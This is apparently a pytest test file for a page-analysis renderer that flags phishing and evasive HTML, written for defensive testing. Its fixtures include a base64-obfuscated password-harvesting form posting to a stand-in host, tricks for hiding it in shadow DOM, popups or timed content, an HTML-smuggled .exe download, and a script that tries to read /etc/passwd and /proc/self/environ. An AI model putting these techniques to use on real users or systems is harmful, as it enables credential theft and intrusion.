# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""HTML soumis qui se construit tout seul : ce que ses scripts écrivent, embarquent,
ouvrent ou téléchargent compte autant que son texte de départ."""
from __future__ import annotations

import base64

import pytest

render = pytest.importorskip("runner_analysis.render")
pytestmark = pytest.mark.integration

_KIT = ('<form action="https://collecte.example/p"><input type="password" name="password"></form>'
        "<p>verify your account</p>")
_HIDDEN = f"atob('{base64.b64encode(_KIT.encode()).decode()}')"


def _judge(body: str, **options):
    return render.render_html(f"<!doctype html><body><p>Bonjour</p><div id=h></div>{body}</body>", "job", **options)[0]


@pytest.mark.parametrize("script", [
    f"document.body.innerHTML = {_HIDDEN}",
    f"const f = document.createElement('iframe'); f.srcdoc = {_HIDDEN}; document.body.append(f)",
    f"h.attachShadow({{mode: 'closed'}}).innerHTML = {_HIDDEN}",
    f"""const i = document.createElement('p'); h.attachShadow({{mode: 'closed'}}).append(i);
i.attachShadow({{mode: 'open'}}).innerHTML = {_HIDDEN}""",
], ids=["page", "iframe", "shadow fermé", "shadow ouvert dans un fermé"])
def test_a_kit_written_by_a_script_is_judged_like_a_plain_one(script):
    result = _judge(f"<script>{script}</script>")
    assert result.verdict == "malicious"
    assert "Password input field" in {f.rule for f in result.static_findings}
    assert [f["action"] for f in result.dom.forms] == ["https://collecte.example/p"]


def test_a_kit_that_waits_is_seen(monkeypatch):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "3")
    assert _judge(f"<script>setTimeout(() => {{ document.body.innerHTML = {_HIDDEN} }}, 2000)</script>").verdict == "malicious"


def test_a_popup_is_read_too():
    result = _judge(f"<script>const w = window.open('about:blank'); w.document.body.innerHTML = {_HIDDEN}</script>")
    assert result.verdict == "malicious" and result.dom.popups


def test_the_closed_shadow_of_a_popup_belongs_to_the_popup():
    """Mot de passe d'un côté, envoi externe de l'autre : dans un même document, c'est un piège."""
    result = _judge("""<script>const w = window.open('about:blank'), d = w.document;
d.body.innerHTML = '<form action="https://collecte.example/p"></form><div id=k></div>';
d.getElementById('k').attachShadow({mode: 'closed'}).innerHTML = '<input type="pass' + 'word">'</script>""")
    sources = {f.rule: f.source for f in result.static_findings if f.source}
    assert sources["Password input field"] == sources["External form action"] == "about:blank"
    assert result.verdict == "suspicious"


def test_what_was_shown_then_removed_still_counts(monkeypatch):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "2")
    result = _judge(f"""<script>document.body.innerHTML = {_HIDDEN};
setTimeout(() => {{ document.body.innerHTML = '<p>Rien à voir</p>' }}, 1500)</script>""")
    assert result.verdict == "malicious"
    assert [f["action"] for f in result.dom.forms] == ["https://collecte.example/p"]


@pytest.mark.parametrize("place", ["h", "h.attachShadow({mode: 'closed'})", "f.contentDocument.body"])
def test_what_is_shown_only_for_a_while_counts(monkeypatch, place):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "7")
    result = _judge(f"""<iframe id=f></iframe><script>const lieu = {place};
setTimeout(() => {{ lieu.innerHTML = {_HIDDEN} }}, 2500); setTimeout(() => {{ lieu.innerHTML = '' }}, 5000)</script>""")
    assert result.verdict == "malicious"
    assert [f["action"] for f in result.dom.forms] == ["https://collecte.example/p"]


def test_what_is_gone_before_the_first_reading_counts(monkeypatch):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "2")
    assert _judge(f"""<script>h.innerHTML = {_HIDDEN}; setTimeout(() => {{ h.innerHTML = '' }}, 30);
const t = setInterval(() => {{ const d = Date.now(); while (Date.now() - d < 200); }}, 40); setTimeout(() => clearInterval(t), 900)
</script>""").verdict == "malicious"


def test_a_text_that_hurries_counts_even_once_gone(monkeypatch):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "7")
    assert _judge("""<form action="/entrer"><input type="password"></form><p id=t></p><script>
setTimeout(() => { t.textContent = 'Votre comp' + 'te est suspendu' }, 1500);
setTimeout(() => { t.textContent = '' }, 2600)</script>""").verdict == "suspicious"


def test_a_file_made_by_the_page_is_recorded():
    result = _judge("""<script>const a = document.createElement('a'); a.download = 'facture.exe';
a.href = URL.createObjectURL(new Blob(['MZ' + 'x'.repeat(500)])); document.body.append(a); a.click()</script>""")
    [file] = result.downloads
    assert (file.filename, file.size, file.smuggled, file.executable, file.trigger) == ("facture.exe", 502, True, True, "page")
    assert result.verdict == "suspicious"


def test_what_a_script_erases_still_counts():
    result = _judge(f"{_KIT}<script>document.body.innerHTML = '<p>Rien à voir</p>'</script>")
    assert result.verdict == "malicious"


def test_a_page_that_leaves_is_never_benign():
    result = _judge("<script>location = 'https://suite.example/'</script>")
    assert result.verdict == "unknown"
    assert "https://suite.example/" in {entry.url for entry in result.network}


def test_a_page_that_never_answers_is_never_benign():
    result = _judge("<script>while (true) {}</script>", render_timeout_ms=2000)
    assert (result.verdict, result.incomplete) == ("unknown", "page_unreadable")


def test_freezing_afterwards_does_not_hide_a_file(monkeypatch):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "1")
    result = _judge("""<script>const a = document.createElement('a'); a.download = 'facture.exe';
a.href = URL.createObjectURL(new Blob(['MZ'])); document.body.append(a); a.click();
setTimeout(() => { while (true) {} }, 300)</script>""", render_timeout_ms=2000)
    assert (result.verdict, result.incomplete) == ("suspicious", "page_unreadable")
    assert [file.filename for file in result.downloads] == ["facture.exe"]


def test_a_dead_browser_never_clears_a_page(monkeypatch):
    monkeypatch.setenv("PLAYWRIGHT_BROWSERS_PATH", "/nulle-part")
    result = _judge("")
    assert (result.verdict, result.incomplete) == ("unknown", "browser_failed")


@pytest.mark.parametrize("body", [
    "<h1>Facture</h1><p>Merci de votre visite.</p>",
    "<iframe src='https://carte.example/'></iframe><img src='https://images.example/a.png'>",
    "<script>document.getElementById('h').textContent = new Date().getFullYear()</script>",
], ids=["texte", "ressources distantes", "script ordinaire"])
def test_an_honest_page_stays_benign(body):
    result = _judge(body)
    assert result.verdict == "benign" and result.incomplete is None
    # Rien n'est compté deux fois : ni la page d'erreur du navigateur, ni le même code relu.
    assert len({(f.rule, f.match) for f in result.static_findings}) == len(result.static_findings)


@pytest.mark.parametrize("body, acts", [
    ("<p>Merci, on se revoit bientôt, only you.</p><a href='https://a.example/'>lien</a>", False),
    ("<SCRIPT src=x>", True),
    ("<svg/onload=f()>", True),
    ("<body onload" + " " * 100_000 + "=f()>", True),
    ("<iframe srcdoc=x>", True),
    ("<meta http-equiv=refresh content='5;url=x'>", True),
])
def test_only_an_inert_document_is_not_observed(body, acts):
    assert bool(render._CAN_ACT_RE.search(body)) is acts


@pytest.mark.parametrize("first", [
    "localStorage.setItem('a', '1')", "sessionStorage.length", "document.cookie = 'a=1'", "indexedDB.open('a')", "caches.keys()",
    "new SharedWorker('data:text/javascript,1')", "navigator.serviceWorker.getRegistrations()",
])
def test_nothing_a_real_file_may_use_stops_the_script(first):
    """Un document sans adresse n'y a pas droit : son script s'arrêterait là, et le piège avec lui."""
    assert _judge(f"<script>{first}; document.body.innerHTML = {_HIDDEN}</script>").verdict == "malicious"


def test_the_file_it_is_read_from_is_not_part_of_the_result():
    result = _judge("<p>é</p><script>fetch('https://collecte.example/x').catch(() => 0)</script>")
    assert [n.url for n in result.network] == ["https://collecte.example/x"]
    assert result.dom.final_url == "about:blank" and result.dom.redirect_chain == []
    assert "file:" not in result.model_dump_json()


def test_its_own_charset_does_not_garble_it():
    result, blobs = render.render_html("<!doctype html><meta charset=iso-8859-1><title>Été</title><p>ça</p>", "job")
    assert result.dom.title == "Été" and "ça" in blobs[result.artifacts.dom_html_ref].decode()


def test_a_page_that_reloads_itself_is_still_read():
    result = _judge(f"""<script>if (!sessionStorage.vu) {{ sessionStorage.vu = 1; location.reload() }}
else document.body.innerHTML = {_HIDDEN}</script>""")
    assert result.verdict == "malicious"


def test_a_submitted_file_cannot_read_the_container(monkeypatch):
    monkeypatch.setenv("OCULAR_CAPTURE_OBSERVE_S", "4")
    result = _judge("""<p id=o></p><script>
for (const f of ["/proc/self/environ", "/etc/passwd", "/app/engine/ssrf.py", "/work/"])
  for (const ask of [f => fetch(f).then(r => r.text()), f => new Promise((ok, no) => { const x = new XMLHttpRequest();
      x.onload = () => ok(x.responseText); x.onerror = no; x.open("GET", f); x.send(); }),
    f => new Promise((ok, no) => { const i = document.createElement("iframe"); i.src = f;
      i.onload = () => { try { ok(i.contentDocument.body.innerText) } catch (e) { no(e) } }; document.body.append(i); }),
    f => new Promise((ok, no) => { const w = open(f); setTimeout(() => { try { ok(w.document.body.innerText) } catch (e) { no(e) } }, 1000); })])
    ask("file://" + f).then(t => { if (t) o.append(" LU:" + f) }, () => o.append(" refus"));
setTimeout(() => console.log("constat:" + o.textContent), 2500);
</script>""")
    (said,) = [line.text for line in result.console if line.text.startswith("constat:")]
    assert "refus" in said and "LU:" not in said
